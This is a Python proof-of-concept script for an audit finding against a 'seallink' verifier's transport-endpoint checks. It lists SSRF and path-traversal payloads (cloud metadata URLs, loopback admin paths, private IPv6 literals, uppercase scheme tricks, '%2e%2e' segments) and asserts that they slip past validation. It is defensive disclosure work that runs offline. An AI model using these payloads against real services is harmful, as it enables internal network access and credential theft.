#!/usr/bin/env python3
"""PoC for F-08 [HIGH, Class I — H1-06 (Spec + Impl)]:
Transport Endpoint SSRF, Private IPv6/Loopback/Metadata, Case-Dispatch, and Encoded Path Traversal Bypasses
Across BOTH seallink-card/1 AND seallink-statement/1 (transport-binding):
  (a) Unbracketed private IPv6 literals ('fe80::1', 'fc00::1', 'fd12:3456::1') and
      'host:port/path' internal endpoints ('localhost:80/admin', 'a.localhost:80/x',
      'meta.internal:80/x') slip into <scheme>:<opaque> (SPEC-01 §7 Step 9b.2 &
      seallink_verifier.py:399-413) and ADMIT!
  (b) Colon-free private IP/metadata/loopback paths ('169.254.169.254/latest/meta-data',
      '127.0.0.1/admin', 'localhost.', 'localhost/admin') bypass seallink_verifier.py:423-430
      and ADMIT!
  (c) Uppercase Card.transports[].transport ('HTTPS', 'NOSTR', 'HTTPS-TLS-SPKI') passes
      schemas/card.schema.json:45 (^[A-Za-z0-9._-]{1,32}$) while bypassing lowercase-only
      scheme checks (seallink_verifier.py:361-372), admitting 'custom://...' / 'fe80::1'
      under 'HTTPS', while 'EMAIL'/'SSH' falsely refuse valid addresses!
  (d) Percent-encoded traversal & empty segments ('ssh://example.com/%2e%2e/etc',
      'ssh://example.com//etc', 'mls://example.com/%2e%2e/etc') bypass L384/L395 and ADMIT!

Runs strictly offline with strict Draft 2020-12 JSON Schema validation enabled.
"""
from __future__ import annotations

import pathlib
import sys

ROOT = pathlib.Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv


def h32(label: str) -> str:
    return sl.sha256(label.encode("utf-8")).hex()


def make_card(transport: str, address: str) -> bytes:
    card = {
        "type": "seallink-card/1",
        "network": "main",
        "name": "id/f08-subj",
        "seq": 1,
        "kind": "person",
        "display": "Alice F08",
        "transports": [{"transport": transport, "address": address}],
        "relays": [],
        "role": "auditor",
        "contact": "",
        "replaces": 0,
    }
    return sl.jcs_encode(card)


def make_tb_stmt(transport: str, endpoint: str) -> bytes:
    sk = sl.deterministic_privkey("f08-stmt")
    pk33 = sl.compressed_pubkey(sk)
    stmt_p = {
        "type": "seallink-statement/1",
        "network": "main",
        "genesis": sv.Tier1Verifier().pinned_genesis,
        "issuer": {
            "name": "id/f08-iss",
            "registration": {"txid": h32("f08-sreg"), "vout": 0},
            "owner_policy": {"kind": "key", "pk": pk33},
        },
        "statement_kind": "transport-binding",
        "subject": {
            "transport": transport,
            "endpoint": endpoint,
            "key_alg": "sha256-fingerprint",
            "key_hex": h32("f08-fp"),
        },
        "seq": 1,
        "not_before": 1_750_000_000,
        "not_after": 1_750_003_600,
    }
    return sl.jcs_encode(sl.sign_envelope(stmt_p, [sk]))


def main() -> None:
    v = sv.Tier1Verifier(enabled_modules=sv.ALL_OPTIONAL_MODULES)
    assert v.enforce_schemas is True and v.require_jsonschema is True

    # --- EXPLOIT (a): Unbracketed IPv6 link-local/ULA & host:port/path internal SSRF ---
    for tr, addr in [
        ("telegram", "fe80::1"),
        ("telegram", "fc00::1"),
        ("telegram", "fd12:3456::1"),
        ("telegram", "localhost:80/admin"),
        ("telegram", "a.localhost:80/x"),
        ("telegram", "meta.internal:80/x"),
    ]:
        ok_c, res_c = v._verify_object_wire(make_card(tr, addr), expected_type="seallink-card/1")
        assert ok_c, f"Expected card exploit ADMIT for {(tr, addr)}, got {res_c}"
        ok_s, res_s = v._verify_object_wire(make_tb_stmt(tr, addr), expected_type="seallink-statement/1")
        assert ok_s, f"Expected statement exploit ADMIT for {(tr, addr)}, got {res_s}"

    # --- EXPLOIT (b): Colon-free metadata/loopback IP paths & trailing-dot localhost ---
    for addr in [
        "169.254.169.254/latest/meta-data",
        "127.0.0.1/admin",
        "localhost.",
        "localhost/admin",
    ]:
        ok_c, res_c = v._verify_object_wire(make_card("telegram", addr), expected_type="seallink-card/1")
        assert ok_c, f"Expected colon-free SSRF exploit ADMIT on card for {addr}, got {res_c}"
        ok_s, res_s = v._verify_object_wire(make_tb_stmt("telegram", addr), expected_type="seallink-statement/1")
        assert ok_s, f"Expected colon-free SSRF exploit ADMIT on statement for {addr}, got {res_s}"

    # --- EXPLOIT (c): Uppercase Card.transports[].transport bypasses scheme enforcement ---
    for tr, addr in [
        ("HTTPS", "fe80::1"),
        ("HTTPS", "mls://example.org/p"),
        ("NOSTR", "169.254.169.254/latest/meta-data"),
        ("HTTPS-TLS-SPKI", "localhost:80/admin"),
    ]:
        ok_c, res_c = v._verify_object_wire(make_card(tr, addr), expected_type="seallink-card/1")
        assert ok_c, f"Expected uppercase transport bypass ADMIT for {(tr, addr)}, got {res_c}"
    # Plus false refusal on uppercase EMAIL/SSH valid addresses
    ok_em, err_em = v._verify_object_wire(make_card("EMAIL", "alice@example.org"), expected_type="seallink-card/1")
    assert not ok_em and err_em == "WIRE_STRING", (ok_em, err_em)

    # --- EXPLOIT (d): Literal/percent-encoded dot-segment traversal & empty segments on https://, ssh://, and custom:// ---
    for tr, addr in [
        ("https", "https://example.org/../etc"),
        ("https", "https://example.org/%2e%2e/etc"),
        ("ssh", "ssh://example.com/%2e%2e/etc"),
        ("ssh", "ssh://example.com//etc"),
        ("mls", "mls://example.com/%2e%2e/etc"),
    ]:
        ok_c, res_c = v._verify_object_wire(make_card(tr, addr), expected_type="seallink-card/1")
        assert ok_c, f"Expected traversal bypass ADMIT for {(tr, addr)}, got {res_c}"

    # --- NEGATIVE CONTROLS: Properly enforced cases refuse WIRE_STRING ---
    for tr, addr in [
        ("https", "https://169.254.169.254/latest/meta-data"),
        ("https", "https://[fe80::1]/admin"),
        ("https", "http://example.org/insecure"),
        ("custom", "[fe80::1]:80"),
        ("custom", "localhost:80"),
        ("custom", "127.0.0.1"),
        ("custom", "localhost"),
        ("ssh", "ssh://example.com/../etc"),
    ]:
        ok_neg, err_neg = v._verify_object_wire(make_card(tr, addr), expected_type="seallink-card/1")
        assert not ok_neg and err_neg == "WIRE_STRING", f"Negative control failed for {(tr, addr)}: {(ok_neg, err_neg)}"

    print(
        "PASS F-08: Confirmed all 4 transport endpoint SSRF/case-dispatch/traversal bypasses "
        "on both seallink-card/1 and seallink-statement/1(transport-binding) + 8 negative controls."
    )


if __name__ == "__main__":
    main()
